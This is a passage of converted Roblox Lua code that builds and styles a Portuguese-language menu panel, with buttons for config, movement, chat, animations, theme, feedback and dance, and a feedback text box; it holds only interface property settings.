Converted["_UIStroke24"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke24"].Color = Color3.fromRGB(255, 255, 255)
Converted["_UIStroke24"].Thickness = 1.2000000476837158
Converted["_UIStroke24"].Parent = Converted["_MenuJogadores"]

Converted["_animaButton"].Font = Enum.Font.FredokaOne
Converted["_animaButton"].Text = ""
Converted["_animaButton"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_animaButton"].TextScaled = true
Converted["_animaButton"].TextSize = 15
Converted["_animaButton"].TextWrapped = true
Converted["_animaButton"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_animaButton"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_animaButton"].BorderColor3 = Color3.fromRGB(245.00000059604645, 197.0000034570694, 255)
Converted["_animaButton"].BorderMode = Enum.BorderMode.Inset
Converted["_animaButton"].BorderSizePixel = 0
Converted["_animaButton"].LayoutOrder = 4
Converted["_animaButton"].Position = UDim2.new(0.500761747, 0, 0.114256524, 0)
Converted["_animaButton"].Size = UDim2.new(1, 0, 0.0480000004, 0)
Converted["_animaButton"].Visible = false
Converted["_animaButton"].ZIndex = 2
Converted["_animaButton"].Name = "animaButton"
Converted["_animaButton"].Parent = Converted["_menu"]

Converted["_UICorner63"].BottomLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner63"].BottomRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner63"].CornerRadius = UDim.new(0.300000012, 0)
Converted["_UICorner63"].TopLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner63"].TopRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner63"].Parent = Converted["_animaButton"]

Converted["_UITextSizeConstraint74"].MaxTextSize = 25
Converted["_UITextSizeConstraint74"].Parent = Converted["_animaButton"]

Converted["_TextLabel2"].Font = Enum.Font.FredokaOne
Converted["_TextLabel2"].Text = "animações "
Converted["_TextLabel2"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel2"].TextScaled = true
Converted["_TextLabel2"].TextSize = 14
Converted["_TextLabel2"].TextWrapped = true
Converted["_TextLabel2"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_TextLabel2"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel2"].BackgroundTransparency = 1
Converted["_TextLabel2"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_TextLabel2"].BorderSizePixel = 0
Converted["_TextLabel2"].Position = UDim2.new(0.5, 0, 0.5, 0)
Converted["_TextLabel2"].Size = UDim2.new(0.699999988, 0, 0.699999988, 0)
Converted["_TextLabel2"].Parent = Converted["_animaButton"]

Converted["_UIStroke25"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke25"].Color = Color3.fromRGB(255, 255, 255)
Converted["_UIStroke25"].Thickness = 1.2000000476837158
Converted["_UIStroke25"].Parent = Converted["_animaButton"]

Converted["_MenuMovimento"].Font = Enum.Font.FredokaOne
Converted["_MenuMovimento"].Text = ""
Converted["_MenuMovimento"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_MenuMovimento"].TextScaled = true
Converted["_MenuMovimento"].TextSize = 15
Converted["_MenuMovimento"].TextWrapped = true
Converted["_MenuMovimento"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_MenuMovimento"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_MenuMovimento"].BorderColor3 = Color3.fromRGB(255, 255, 255)
Converted["_MenuMovimento"].BorderMode = Enum.BorderMode.Inset
Converted["_MenuMovimento"].BorderSizePixel = 0
Converted["_MenuMovimento"].LayoutOrder = 2
Converted["_MenuMovimento"].Position = UDim2.new(0.500761747, 0, 0.149412319, 0)
Converted["_MenuMovimento"].Size = UDim2.new(1, 0, 0.0480000004, 0)
Converted["_MenuMovimento"].ZIndex = 2
Converted["_MenuMovimento"].Name = "MenuMovimento"
Converted["_MenuMovimento"].Parent = Converted["_menu"]

Converted["_UICorner64"].BottomLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner64"].BottomRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner64"].CornerRadius = UDim.new(0.300000012, 0)
Converted["_UICorner64"].TopLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner64"].TopRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner64"].Parent = Converted["_MenuMovimento"]

Converted["_UITextSizeConstraint75"].MaxTextSize = 25
Converted["_UITextSizeConstraint75"].Parent = Converted["_MenuMovimento"]

Converted["_TextLabel3"].Font = Enum.Font.FredokaOne
Converted["_TextLabel3"].Text = "Movimento"
Converted["_TextLabel3"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel3"].TextScaled = true
Converted["_TextLabel3"].TextSize = 14
Converted["_TextLabel3"].TextWrapped = true
Converted["_TextLabel3"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_TextLabel3"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel3"].BackgroundTransparency = 1
Converted["_TextLabel3"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_TextLabel3"].BorderSizePixel = 0
Converted["_TextLabel3"].Position = UDim2.new(0.5, 0, 0.5, 0)
Converted["_TextLabel3"].Size = UDim2.new(0.699999988, 0, 0.699999988, 0)
Converted["_TextLabel3"].Parent = Converted["_MenuMovimento"]

Converted["_UIStroke26"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke26"].Color = Color3.fromRGB(255, 255, 255)
Converted["_UIStroke26"].Thickness = 1.2000000476837158
Converted["_UIStroke26"].Parent = Converted["_MenuMovimento"]

Converted["_ConfigButton"].Font = Enum.Font.FredokaOne
Converted["_ConfigButton"].Text = ""
Converted["_ConfigButton"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_ConfigButton"].TextScaled = true
Converted["_ConfigButton"].TextSize = 15
Converted["_ConfigButton"].TextWrapped = true
Converted["_ConfigButton"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_ConfigButton"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_ConfigButton"].BorderColor3 = Color3.fromRGB(255, 255, 255)
Converted["_ConfigButton"].BorderMode = Enum.BorderMode.Inset
Converted["_ConfigButton"].BorderSizePixel = 0
Converted["_ConfigButton"].LayoutOrder = 1
Converted["_ConfigButton"].Position = UDim2.new(0.5, 0, 0.00933261681, 0)
Converted["_ConfigButton"].Size = UDim2.new(1, 0, 0.0480000004, 0)
Converted["_ConfigButton"].ZIndex = 2
Converted["_ConfigButton"].Name = "ConfigButton"
Converted["_ConfigButton"].Parent = Converted["_menu"]

Converted["_UICorner65"].BottomLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner65"].BottomRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner65"].CornerRadius = UDim.new(0.300000012, 0)
Converted["_UICorner65"].TopLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner65"].TopRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner65"].Parent = Converted["_ConfigButton"]

Converted["_UITextSizeConstraint76"].MaxTextSize = 25
Converted["_UITextSizeConstraint76"].Parent = Converted["_ConfigButton"]

Converted["_TextLabel4"].Font = Enum.Font.FredokaOne
Converted["_TextLabel4"].Text = "CONFIG"
Converted["_TextLabel4"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel4"].TextScaled = true
Converted["_TextLabel4"].TextSize = 14
Converted["_TextLabel4"].TextWrapped = true
Converted["_TextLabel4"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_TextLabel4"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel4"].BackgroundTransparency = 1
Converted["_TextLabel4"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_TextLabel4"].BorderSizePixel = 0
Converted["_TextLabel4"].Position = UDim2.new(0.5, 0, 0.5, 0)
Converted["_TextLabel4"].Size = UDim2.new(0.699999988, 0, 0.699999988, 0)
Converted["_TextLabel4"].Parent = Converted["_ConfigButton"]

Converted["_UIStroke27"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke27"].Color = Color3.fromRGB(255, 255, 255)
Converted["_UIStroke27"].Thickness = 1.2000000476837158
Converted["_UIStroke27"].Parent = Converted["_ConfigButton"]

Converted["_ChatButton"].Font = Enum.Font.FredokaOne
Converted["_ChatButton"].Text = ""
Converted["_ChatButton"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_ChatButton"].TextScaled = true
Converted["_ChatButton"].TextSize = 15
Converted["_ChatButton"].TextWrapped = true
Converted["_ChatButton"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_ChatButton"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_ChatButton"].BorderColor3 = Color3.fromRGB(245.00000059604645, 197.0000034570694, 255)
Converted["_ChatButton"].BorderMode = Enum.BorderMode.Inset
Converted["_ChatButton"].BorderSizePixel = 0
Converted["_ChatButton"].LayoutOrder = 3
Converted["_ChatButton"].Position = UDim2.new(0.5, 0, 0.075000003, 0)
Converted["_ChatButton"].Size = UDim2.new(1, 0, 0.0480000004, 0)
Converted["_ChatButton"].ZIndex = 2
Converted["_ChatButton"].Name = "ChatButton"
Converted["_ChatButton"].Parent = Converted["_menu"]

Converted["_UICorner66"].BottomLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner66"].BottomRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner66"].CornerRadius = UDim.new(0.300000012, 0)
Converted["_UICorner66"].TopLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner66"].TopRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner66"].Parent = Converted["_ChatButton"]

Converted["_UITextSizeConstraint77"].MaxTextSize = 25
Converted["_UITextSizeConstraint77"].Parent = Converted["_ChatButton"]

Converted["_TextLabel5"].Font = Enum.Font.FredokaOne
Converted["_TextLabel5"].Text = "Chat"
Converted["_TextLabel5"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel5"].TextScaled = true
Converted["_TextLabel5"].TextSize = 14
Converted["_TextLabel5"].TextWrapped = true
Converted["_TextLabel5"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_TextLabel5"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel5"].BackgroundTransparency = 1
Converted["_TextLabel5"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_TextLabel5"].BorderSizePixel = 0
Converted["_TextLabel5"].Position = UDim2.new(0.5, 0, 0.5, 0)
Converted["_TextLabel5"].Size = UDim2.new(0.699999988, 0, 0.699999988, 0)
Converted["_TextLabel5"].Parent = Converted["_ChatButton"]

Converted["_UIStroke28"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke28"].Color = Color3.fromRGB(255, 255, 255)
Converted["_UIStroke28"].Thickness = 1.2000000476837158
Converted["_UIStroke28"].Parent = Converted["_ChatButton"]

Converted["_UIPadding10"].PaddingBottom = UDim.new(0, 10)
Converted["_UIPadding10"].PaddingLeft = UDim.new(0, 10)
Converted["_UIPadding10"].PaddingRight = UDim.new(0, 10)
Converted["_UIPadding10"].PaddingTop = UDim.new(0, 10)
Converted["_UIPadding10"].Parent = Converted["_menu"]

Converted["_UIListLayout3"].Padding = UDim.new(0.00999999978, 0)
Converted["_UIListLayout3"].SortOrder = Enum.SortOrder.LayoutOrder
Converted["_UIListLayout3"].Parent = Converted["_menu"]

Converted["_UICorner67"].BottomLeftRadius = UDim.new(0.0500000007, 0)
Converted["_UICorner67"].BottomRightRadius = UDim.new(0.0500000007, 0)
Converted["_UICorner67"].CornerRadius = UDim.new(0.0500000007, 0)
Converted["_UICorner67"].TopLeftRadius = UDim.new(0.0500000007, 0)
Converted["_UICorner67"].TopRightRadius = UDim.new(0.0500000007, 0)
Converted["_UICorner67"].Parent = Converted["_menu"]

Converted["_feedbackButton"].Font = Enum.Font.FredokaOne
Converted["_feedbackButton"].Text = ""
Converted["_feedbackButton"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_feedbackButton"].TextScaled = true
Converted["_feedbackButton"].TextSize = 15
Converted["_feedbackButton"].TextWrapped = true
Converted["_feedbackButton"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_feedbackButton"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_feedbackButton"].BorderColor3 = Color3.fromRGB(245.00000059604645, 197.0000034570694, 255)
Converted["_feedbackButton"].BorderMode = Enum.BorderMode.Inset
Converted["_feedbackButton"].BorderSizePixel = 0
Converted["_feedbackButton"].LayoutOrder = 7
Converted["_feedbackButton"].Position = UDim2.new(0.5, 0, 0.075000003, 0)
Converted["_feedbackButton"].Size = UDim2.new(1, 0, 0.0480000004, 0)
Converted["_feedbackButton"].ZIndex = 2
Converted["_feedbackButton"].Name = "feedbackButton"
Converted["_feedbackButton"].Parent = Converted["_menu"]

Converted["_UICorner68"].BottomLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner68"].BottomRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner68"].CornerRadius = UDim.new(0.300000012, 0)
Converted["_UICorner68"].TopLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner68"].TopRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner68"].Parent = Converted["_feedbackButton"]

Converted["_UITextSizeConstraint78"].MaxTextSize = 25
Converted["_UITextSizeConstraint78"].Parent = Converted["_feedbackButton"]

Converted["_TextLabel6"].Font = Enum.Font.FredokaOne
Converted["_TextLabel6"].Text = "feedback"
Converted["_TextLabel6"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel6"].TextScaled = true
Converted["_TextLabel6"].TextSize = 14
Converted["_TextLabel6"].TextWrapped = true
Converted["_TextLabel6"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_TextLabel6"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel6"].BackgroundTransparency = 1
Converted["_TextLabel6"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_TextLabel6"].BorderSizePixel = 0
Converted["_TextLabel6"].Position = UDim2.new(0.5, 0, 0.5, 0)
Converted["_TextLabel6"].Size = UDim2.new(0.699999988, 0, 0.699999988, 0)
Converted["_TextLabel6"].Parent = Converted["_feedbackButton"]

Converted["_UIStroke29"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke29"].Color = Color3.fromRGB(255, 255, 255)
Converted["_UIStroke29"].Thickness = 1.2000000476837158
Converted["_UIStroke29"].Parent = Converted["_feedbackButton"]

Converted["_temasButton"].Font = Enum.Font.FredokaOne
Converted["_temasButton"].Text = ""
Converted["_temasButton"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_temasButton"].TextScaled = true
Converted["_temasButton"].TextSize = 15
Converted["_temasButton"].TextWrapped = true
Converted["_temasButton"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_temasButton"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_temasButton"].BorderColor3 = Color3.fromRGB(245.00000059604645, 197.0000034570694, 255)
Converted["_temasButton"].BorderMode = Enum.BorderMode.Inset
Converted["_temasButton"].BorderSizePixel = 0
Converted["_temasButton"].LayoutOrder = 6
Converted["_temasButton"].Position = UDim2.new(0.5, 0, 0.075000003, 0)
Converted["_temasButton"].Size = UDim2.new(1, 0, 0.0480000004, 0)
Converted["_temasButton"].ZIndex = 2
Converted["_temasButton"].Name = "temasButton"
Converted["_temasButton"].Parent = Converted["_menu"]

Converted["_UICorner69"].BottomLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner69"].BottomRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner69"].CornerRadius = UDim.new(0.300000012, 0)
Converted["_UICorner69"].TopLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner69"].TopRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner69"].Parent = Converted["_temasButton"]

Converted["_UITextSizeConstraint79"].MaxTextSize = 25
Converted["_UITextSizeConstraint79"].Parent = Converted["_temasButton"]

Converted["_TextLabel7"].Font = Enum.Font.FredokaOne
Converted["_TextLabel7"].Text = "Tema"
Converted["_TextLabel7"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel7"].TextScaled = true
Converted["_TextLabel7"].TextSize = 14
Converted["_TextLabel7"].TextWrapped = true
Converted["_TextLabel7"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_TextLabel7"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel7"].BackgroundTransparency = 1
Converted["_TextLabel7"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_TextLabel7"].BorderSizePixel = 0
Converted["_TextLabel7"].Position = UDim2.new(0.5, 0, 0.5, 0)
Converted["_TextLabel7"].Size = UDim2.new(0.699999988, 0, 0.699999988, 0)
Converted["_TextLabel7"].Parent = Converted["_temasButton"]

Converted["_UIStroke30"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke30"].Color = Color3.fromRGB(255, 255, 255)
Converted["_UIStroke30"].Thickness = 1.2000000476837158
Converted["_UIStroke30"].Parent = Converted["_temasButton"]

Converted["_UIGradient"].Color = ColorSequence.new{
	ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)),
	ColorSequenceKeypoint.new(0.4102112650871277, Color3.fromRGB(185.75000792741776, 185.75000792741776, 185.75000792741776)),
	ColorSequenceKeypoint.new(1, Color3.fromRGB(150.0000062584877, 150.0000062584877, 150.0000062584877))
}
Converted["_UIGradient"].Rotation = 90
Converted["_UIGradient"].Parent = Converted["_menu"]

Converted["_danceButton"].Font = Enum.Font.FredokaOne
Converted["_danceButton"].Text = ""
Converted["_danceButton"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_danceButton"].TextScaled = true
Converted["_danceButton"].TextSize = 15
Converted["_danceButton"].TextWrapped = true
Converted["_danceButton"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_danceButton"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_danceButton"].BorderColor3 = Color3.fromRGB(245.00000059604645, 197.0000034570694, 255)
Converted["_danceButton"].BorderMode = Enum.BorderMode.Inset
Converted["_danceButton"].BorderSizePixel = 0
Converted["_danceButton"].LayoutOrder = 8
Converted["_danceButton"].Position = UDim2.new(0.5, 0, 0.075000003, 0)
Converted["_danceButton"].Size = UDim2.new(1, 0, 0.0480000004, 0)
Converted["_danceButton"].ZIndex = 2
Converted["_danceButton"].Name = "danceButton"
Converted["_danceButton"].Parent = Converted["_menu"]

Converted["_UICorner70"].BottomLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner70"].BottomRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner70"].CornerRadius = UDim.new(0.300000012, 0)
Converted["_UICorner70"].TopLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner70"].TopRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner70"].Parent = Converted["_danceButton"]

Converted["_UITextSizeConstraint80"].MaxTextSize = 25
Converted["_UITextSizeConstraint80"].Parent = Converted["_danceButton"]

Converted["_TextLabel8"].Font = Enum.Font.FredokaOne
Converted["_TextLabel8"].Text = "Dance"
Converted["_TextLabel8"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel8"].TextScaled = true
Converted["_TextLabel8"].TextSize = 14
Converted["_TextLabel8"].TextWrapped = true
Converted["_TextLabel8"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_TextLabel8"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel8"].BackgroundTransparency = 1
Converted["_TextLabel8"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_TextLabel8"].BorderSizePixel = 0
Converted["_TextLabel8"].Position = UDim2.new(0.5, 0, 0.5, 0)
Converted["_TextLabel8"].Size = UDim2.new(0.699999988, 0, 0.699999988, 0)
Converted["_TextLabel8"].Parent = Converted["_danceButton"]

Converted["_UIStroke31"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke31"].Color = Color3.fromRGB(255, 255, 255)
Converted["_UIStroke31"].Thickness = 1.2000000476837158
Converted["_UIStroke31"].Parent = Converted["_danceButton"]

Converted["_feedbackFrame"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_feedbackFrame"].BackgroundTransparency = 0.800000011920929
Converted["_feedbackFrame"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_feedbackFrame"].BorderSizePixel = 0
Converted["_feedbackFrame"].Position = UDim2.new(0.31099999, 0, 0.167999998, 0)
Converted["_feedbackFrame"].Size = UDim2.new(0.675999999, 0, 0.809000015, 0)
Converted["_feedbackFrame"].Visible = false
Converted["_feedbackFrame"].Name = "feedbackFrame"
Converted["_feedbackFrame"].Parent = Converted["_mainFrame"]

Converted["_UIAspectRatioConstraint2"].AspectRatio = 1.1325212717056274
Converted["_UIAspectRatioConstraint2"].AspectType = Enum.AspectType.ScaleWithParentSize
Converted["_UIAspectRatioConstraint2"].Parent = Converted["_feedbackFrame"]

Converted["_TextLabel9"].Font = Enum.Font.FredokaOne
Converted["_TextLabel9"].Text = "Deixe seu feedback aqui sobre o que está achando do painel ou escreva sugestões de comandos para melhorar."
Converted["_TextLabel9"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel9"].TextScaled = true
Converted["_TextLabel9"].TextSize = 14
Converted["_TextLabel9"].TextWrapped = true
Converted["_TextLabel9"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel9"].BackgroundTransparency = 1
Converted["_TextLabel9"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_TextLabel9"].BorderSizePixel = 0
Converted["_TextLabel9"].LayoutOrder = 2
Converted["_TextLabel9"].Size = UDim2.new(1, 0, 0.153999999, 0)
Converted["_TextLabel9"].Parent = Converted["_feedbackFrame"]

Converted["_UIStroke32"].Parent = Converted["_TextLabel9"]

Converted["_UITextSizeConstraint81"].MaxTextSize = 16
Converted["_UITextSizeConstraint81"].Parent = Converted["_TextLabel9"]

Converted["_TextLabel10"].Font = Enum.Font.FredokaOne
Converted["_TextLabel10"].Text = "feedback"
Converted["_TextLabel10"].TextColor3 = Color3.fromRGB(255, 0, 4.000000236555934)
Converted["_TextLabel10"].TextScaled = true
Converted["_TextLabel10"].TextSize = 14
Converted["_TextLabel10"].TextWrapped = true
Converted["_TextLabel10"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel10"].BackgroundTransparency = 1
Converted["_TextLabel10"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_TextLabel10"].BorderSizePixel = 0
Converted["_TextLabel10"].LayoutOrder = 1
Converted["_TextLabel10"].Size = UDim2.new(1, 0, 0.115000002, 0)
Converted["_TextLabel10"].Parent = Converted["_feedbackFrame"]

Converted["_UITextSizeConstraint82"].MaxTextSize = 35
Converted["_UITextSizeConstraint82"].Parent = Converted["_TextLabel10"]

Converted["_escrita1"].Font = Enum.Font.SourceSans
Converted["_escrita1"].PlaceholderColor3 = Color3.fromRGB(255, 255, 255)
Converted["_escrita1"].PlaceholderText = "Digite uma mensagem"
Converted["_escrita1"].Text = ""
Converted["_escrita1"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_escrita1"].TextScaled = true
Converted["_escrita1"].TextSize = 20
Converted["_escrita1"].TextWrapped = true
Converted["_escrita1"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_escrita1"].TextYAlignment = Enum.TextYAlignment.Top
Converted["_escrita1"].BackgroundColor3 = Color3.fromRGB(47.0000009983778, 47.0000009983778, 47.0000009983778)
Converted["_escrita1"].BackgroundTransparency = 0.699999988079071
Converted["_escrita1"].BorderColor3 = Color3.fromRGB(255, 255, 255)
Converted["_escrita1"].BorderSizePixel = 0
Converted["_escrita1"].LayoutOrder = 3
Converted["_escrita1"].Size = UDim2.new(1, 0, 0.541999996, 0)
Converted["_escrita1"].Name = "escrita"
Converted["_escrita1"].Parent = Converted["_feedbackFrame"]

Converted["_UIPadding11"].PaddingBottom = UDim.new(0.0359999985, 0)
Converted["_UIPadding11"].PaddingLeft = UDim.new(0.0199999996, 0)
Converted["_UIPadding11"].PaddingRight = UDim.new(0.0199999996, 0)
Converted["_UIPadding11"].PaddingTop = UDim.new(0.0359999985, 0)
Converted["_UIPadding11"].Parent = Converted["_escrita1"]

Converted["_UITextSizeConstraint83"].MaxTextSize = 16
Converted["_UITextSizeConstraint83"].Parent = Converted["_escrita1"]

Converted["_UICorner71"].BottomLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner71"].BottomRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner71"].CornerRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner71"].TopLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner71"].TopRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner71"].Parent = Converted["_escrita1"]

Converted["_UIStroke33"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke33"].Color = Color3.fromRGB(184.00000423192978, 184.00000423192978, 184.00000423192978)
Converted["_UIStroke33"].Parent = Converted["_escrita1"]

Converted["_UIStroke34"].Parent = Converted["_escrita1"]

Converted["_EnviarFeed"].Font = Enum.Font.FredokaOne
Converted["_EnviarFeed"].Text = "Enviar"
Converted["_EnviarFeed"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_EnviarFeed"].TextScaled = true
Converted["_EnviarFeed"].TextSize = 14
Converted["_EnviarFeed"].TextWrapped = true
Converted["_EnviarFeed"].BackgroundColor3 = Color3.fromRGB(0, 170.0000050663948, 0)
Converted["_EnviarFeed"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_EnviarFeed"].BorderSizePixel = 0
Converted["_EnviarFeed"].LayoutOrder = 4
Converted["_EnviarFeed"].Size = UDim2.new(0.540000021, 0, 0.119999997, 0)
Converted["_EnviarFeed"].Name = "EnviarFeed"
Converted["_EnviarFeed"].Parent = Converted["_feedbackFrame"]

Converted["_UICorner72"].Parent = Converted["_EnviarFeed"]

Converted["_UITextSizeConstraint84"].MaxTextSize = 18
Converted["_UITextSizeConstraint84"].Parent = Converted["_EnviarFeed"]

Converted["_UIPadding12"].PaddingBottom = UDim.new(0.119999997, 0)
Converted["_UIPadding12"].PaddingLeft = UDim.new(0.0599999987, 0)
Converted["_UIPadding12"].PaddingRight = UDim.new(0.0599999987, 0)
Converted["_UIPadding12"].PaddingTop = UDim.new(0.119999997, 0)
Converted["_UIPadding12"].Parent = Converted["_EnviarFeed"]

Converted["_UIPadding13"].PaddingBottom = UDim.new(0.0329999998, 0)
Converted["_UIPadding13"].PaddingLeft = UDim.new(0.0320000015, 0)
Converted["_UIPadding13"].PaddingRight = UDim.new(0.0320000015, 0)
Converted["_UIPadding13"].PaddingTop = UDim.new(0.0329999998, 0)
Converted["_UIPadding13"].Parent = Converted["_feedbackFrame"]

Converted["_UIListLayout4"].Padding = UDim.new(0.0219999999, 0)
Converted["_UIListLayout4"].HorizontalAlignment = Enum.HorizontalAlignment.Center
Converted["_UIListLayout4"].SortOrder = Enum.SortOrder.LayoutOrder
Converted["_UIListLayout4"].Parent = Converted["_feedbackFrame"]

Converted["_UIGradient1"].Color = ColorSequence.new{
	ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)),
	ColorSequenceKeypoint.new(0.4102112650871277, Color3.fromRGB(185.75000792741776, 185.75000792741776, 185.75000792741776)),
	ColorSequenceKeypoint.new(1, Color3.fromRGB(150.0000062584877, 150.0000062584877, 150.0000062584877))
}
Converted["_UIGradient1"].Rotation = 90
Converted["_UIGradient1"].Parent = Converted["_feedbackFrame"]

Converted["_UICorner73"].BottomLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner73"].BottomRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner73"].CornerRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner73"].TopLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner73"].TopRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner73"].Parent = Converted["_feedbackFrame"]

Converted["_Temas"].BackgroundColor3 = Color3.fromRGB(170.0000050663948, 170.0000050663948, 170.0000050663948)
Converted["_Temas"].BackgroundTransparency = 0.800000011920929
Converted["_Temas"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Temas"].BorderSizePixel = 0
Converted["_Temas"].Position = UDim2.new(0.31099999, 0, 0.167999998, 0)
Converted["_Temas"].Size = UDim2.new(0.675999999, 0, 0.809000015, 0)
Converted["_Temas"].Visible = false
Converted["_Temas"].Name = "Temas"
Converted["_Temas"].Parent = Converted["_mainFrame"]

Converted["_UICorner74"].BottomLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner74"].BottomRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner74"].CornerRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner74"].TopLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner74"].TopRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner74"].Parent = Converted["_Temas"]

Converted["_framestema"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_framestema"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_framestema"].BorderSizePixel = 0
Converted["_framestema"].Size = UDim2.new(1, 0, 1, 0)
Converted["_framestema"].Name = "framestema"
